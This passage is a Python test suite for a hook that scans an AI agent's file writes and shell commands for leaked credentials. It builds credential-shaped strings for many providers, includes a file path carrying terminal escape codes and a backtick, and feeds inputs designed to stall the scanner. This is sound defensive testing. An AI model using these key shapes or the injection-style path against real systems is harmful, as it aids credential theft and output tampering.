                        "token: ${{ secrets.NPM_TOKEN_2024 }}", "const password = hashPassword(input)",
                        "Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
                        "plain text with no secrets at all"):
            with self.subTest(content=content):
                self.assertEqual(self.write(content), (0, None))

    def test_example_env_and_test_paths(self):
        generic = 'DB_PASSWORD="r9Kq2mXv7Lp4Zt8w"\n'
        self.assertEqual(self.write(generic, path="/proj/.env.example"), (0, None))
        self.assertEqual(self.write(generic, path="/proj/tests/fixtures/seed.py"), (0, None))
        self.assertEqual(self.write(generic, path="/proj/src/db.test.ts"), (0, None))
        self.assertEqual(self.write(generic, path="/proj/src/db.ts")[1]["permissionDecision"], "ask")
        # A real-shaped provider key in an example file is still a leak.
        self.assertEqual(self.write(f"AWS_ACCESS_KEY_ID={AWS}", path="/proj/.env.example")[1]["permissionDecision"], "ask")

    def test_never_denies_and_malformed_input_passes(self):
        _, out = self.write(AWS + "\n" + PEM + GHP)
        self.assertEqual(out["permissionDecision"], "ask")
        for payload in ("", "{", "[]", '{"tool_name":"Write"}', '{"tool_name":"Write","tool_input":[]}'):
            with self.subTest(payload=payload):
                self.assertEqual(call(self.s, payload), (0, None))
        self.assertEqual(call(self.s, hook_input("Read", {"file_path": "/x"})), (0, None))

    def test_hostile_path_is_sanitised(self):
        _, out = self.write(AWS, path="/p/\x1b[31mevil`\n.ts")
        text = json.dumps(out, ensure_ascii=False)
        self.assertNotIn("\x1b", text)
        self.assertNotIn("`", text)


def _rand(n, alphabet="aB3dE5fG7hJ9kL1mN3pQ5rS7tV9wX1yZ2cR4"):
    """Deterministic pseudo-random filler, assembled at run time (no key-shaped literal in the repo)."""
    return "".join(alphabet[(i * 7 + i // 3) % len(alphabet)] for i in range(n))


class SecretGuardReviewFixes(unittest.TestCase):
    def setUp(self):
        self.s = load("secret-write-guard")

    def write(self, content, path="/proj/src/config.ts"):
        return call(self.s, hook_input("Write", {"file_path": path, "content": content}))

    def test_adversarial_inputs_finish_fast(self):
        # Each used to take seconds (7.3 s for 50 KB base64url) and blew the 5 s hook timeout.
        import base64
        import time
        n = 200_000
        blob = base64.urlsafe_b64encode(bytes((i * 131 + 7) % 256 for i in range(n * 3 // 4))).decode()
        cases = {"base64url": f'const wasm = "{blob}";', "a-": "a-" * (n // 2), "a=": "a=" * (n // 2),
                 "token=": "token=" * (n // 6), "eyJ": "eyJ" * (n // 3), "sk-": "sk-" * (n // 3),
                 "url": "x://" + "a:" * (n // 2), "bearer": "bearer " * (n // 7), "words": "tok sec pwd key " * (n // 16),
                 "name run": "api_key_" * (n // 8) + "=x", "pem": ("-----BEGIN " + "PRIVATE KEY-----") * (n // 27),
                 "hooks": "https://hooks.slack.com/services/" * (n // 33), "quotes": '"a":"' * (n // 5),
                 "short lines": "API_KEY=abc\n" * (n // 12)}
        for label, text in cases.items():
            with self.subTest(case=label):
                t = time.monotonic()
                self.s.scan(text, "/proj/src/x.js")
                self.assertLess(time.monotonic() - t, 1.0)

    def test_secret_after_a_huge_blob_is_still_found(self):
        blob = "A" * 300_000
        _, out = self.write(f'const wasm = "{blob}";\nconst k = "{AWS}";\n')
        self.assertEqual(out["permissionDecision"], "ask")
        self.assertIn("AWS access key ID", out["permissionDecisionReason"])

    def test_overlong_lines_are_read_at_head_and_tail(self):
        line = "x" * 20_000
        head = f"API_KEY={_rand(24)} " + line
        tail = line + f" SESSION_SECRET={_rand(24)}"
        middle = line + f" DB_PASSWORD={_rand(24)} " + line
        self.assertEqual(len(self.s.scan(head, "a.py")), 1)
        self.assertEqual(len(self.s.scan(tail, "a.py")), 1)
        self.assertEqual(self.s.scan(middle, "a.py"), [])          # documented limit

    def test_time_budget_answers_ask_not_silence(self):
        self.s.TIME_BUDGET = -1.0                                     # already expired
        _, out = self.write("hello world\n")
        self.assertEqual(out["permissionDecision"], "ask")
        self.assertIn("could not finish scanning", out["permissionDecisionReason"])

    def test_new_provider_shapes(self):
        cases = {
            "OpenAI API key (legacy)": "sk-" + _rand(48),
            "OpenAI API key": "sk-" + "None-" + _rand(40),
            "Google API key": "AI" + "za" + _rand(35),
            "bearer token": "Authorization: Bearer " + _rand(40),
            "Slack token": "xa" + "pp-1-" + _rand(11) + "-" + "1234567890123" + "-" + _rand(32, "0123456789abcdef"),
            "Hugging Face token": "h" + "f_" + _rand(34),
            "Slack webhook URL": "https://hooks.slack.com/services/T" + _rand(8).upper() + "/B" + _rand(8).upper() + "/" + _rand(24),
            "password in URL": "DATABASE_URL=postgres://admin:" + _rand(20) + "@db.acme.io:5432/app",
            "generic assignment": "STRIPE_KEY=" + _rand(32),
        }
        for label, content in cases.items():
            with self.subTest(label=label):
                _, out = self.write(content + "\n")
                self.assertEqual(out["permissionDecision"], "ask", content[:20])
                self.assertIn(label, out["permissionDecisionReason"])
        self.assertIn("generic assignment", self.write("const stripeKey = '" + _rand(32) + "'")[1]["permissionDecisionReason"])

    def test_false_positives_are_skipped(self):
        for content in ("SECRET_FILE=/run/secrets/db_password_v2", "PASSWORD_HASH_ALGO=argon2id19m65536t3p4",
                        "API_KEY_ID=550e8400-e29b-41d4-a716-446655440000", "TOKEN_TTL_SECONDS=3600",
                        "DATABASE_URL=postgres://postgres:postgres@localhost:5432/app",
                        "DATABASE_URL=postgres://user:${DB_PASSWORD}@db:5432/app",
                        "cache_key = 'user123profile456'", "SECRET_NAME=prod-db-credentials-2024",
                        "Authorization: Bearer ${token}", "monkey=a1b2c3d4e5f6g7h8i9"):
            with self.subTest(content=content):
                self.assertEqual(self.write(content), (0, None))

    def test_redaction_never_prints_name_or_length(self):
        secret_name = "MyS3cr3tV4lu3XyZpwd"
        value = _rand(16)
        _, out = self.write(f"{secret_name}={value}\n", path="/proj/a.py")
        reason = out["permissionDecisionReason"]
        self.assertIn("generic assignment", reason)
        self.assertIn(f"'{value[:4]}...'", reason)
        self.assertNotIn("S3cr3t", reason)
        self.assertNotIn(value[:5], reason)
        self.assertNotIn("chars", reason)
        self.assertNotIn(str(len(value)), reason.replace("line 1", ""))


class SecretGuardRound2(unittest.TestCase):
    def setUp(self):
        self.s = load("secret-write-guard")

    def write(self, content, path="/proj/src/config.ts", tool="Write"):
        ti = {"file_path": path, "content": content} if tool == "Write" else {"command": content}
        return call(self.s, hook_input(tool, ti))

    def test_lines_near_the_long_line_cap_are_fast(self):
        # Review round 2: [^\\n]{8193,} was retried from every position: 2 MB of 8000-char lines took 6.4 s.
        import time
        limit = 1.5 if sys.version_info >= (3, 11) else 3.0
        for width in (4000, 8000, 8192, 8193):
            for fill in ("a", "aB3d"):
                with self.subTest(width=width, fill=fill):
                    line = (fill * width)[:width]
                    text = (line + "\n") * (2_000_000 // (width + 1))
                    t = time.monotonic()
                    self.assertEqual(self.write(text), (0, None))
                    self.assertLess(time.monotonic() - t, limit)
        cmd = "cat > big.txt <<'EOF'\n" + ("a" * 8000 + "\n") * 250 + "EOF"
        t = time.monotonic()
        self.assertEqual(self.write(cmd, tool="Bash"), (0, None))
        self.assertLess(time.monotonic() - t, limit)

    def test_pem_needs_a_body_on_the_next_lines(self):
        hdr = "-----BEGIN RSA " + "PRIVATE KEY-----"
        for content in (f'placeholder="{hdr}"', f'<input placeholder="{hdr}" />',
                        f'"pemHint": "Paste a key that starts with {hdr} and contains your key data '
                        f'abcdefghijklmnopqrstuvwxyz0123456789ABCDEFGH"'):
            with self.subTest(content=content[:30]):
                self.assertEqual(self.write(content), (0, None))
        body = _rand(64, "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/")
        for content in (f"{hdr}\n{body}\n", f'{{"private_key": "{hdr}\\n{body}\\n"}}',
                        f"{hdr}\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,{_rand(32, '0123456789ABCDEF')}\n\n{body}\n"):
            with self.subTest(content=content[:40]):
                self.assertEqual(self.write(content)[1]["permissionDecision"], "ask")

    def test_identifier_values_are_not_secrets(self):
        for content in ('envKey: "N8N_WEBHOOK_URL"', "secretsManager = 'aws_secretsmanager_1'",
                        "TOKEN_SECRET_ARN=arn:aws:secretsmanager:us-east-1:123456789012:secret:prod-1a2b3c"):
            with self.subTest(content=content):
                self.assertEqual(self.write(content), (0, None))

    def test_more_token_shapes(self):
        cases = {
            "npm access token": "//registry.npmjs.org/:_authToken=" + "npm" + "_" + _rand(36),
            "GitLab token": "glp" + "at-" + _rand(20),
            "SendGrid API key": "S" + "G." + _rand(22) + "." + _rand(43),
            "Twilio key or account SID": "S" + "K" + _rand(32, "0123456789abcdef"),
            "DigitalOcean token": "do" + "p_v1_" + _rand(64, "0123456789abcdef"),
        }
        for label, content in cases.items():
            with self.subTest(label=label):
                _, out = self.write(content + "\n")
                self.assertEqual(out["permissionDecision"], "ask")
                self.assertIn(label, out["permissionDecisionReason"])
        acct = "A" + "C" + _rand(32, "0123456789abcdef")
        self.assertIn("Twilio", self.write(f"sid = '{acct}'")[1]["permissionDecisionReason"])
        for content in ("os.environ['TOKEN'] = '" + _rand(24) + "'", 'os.environ["API_KEY"]="' + _rand(24) + '"'):
            with self.subTest(content=content[:20]):
                self.assertIn("generic assignment", self.write(content, path="/p/a.py")[1]["permissionDecisionReason"])


if __name__ == "__main__":
    unittest.main()
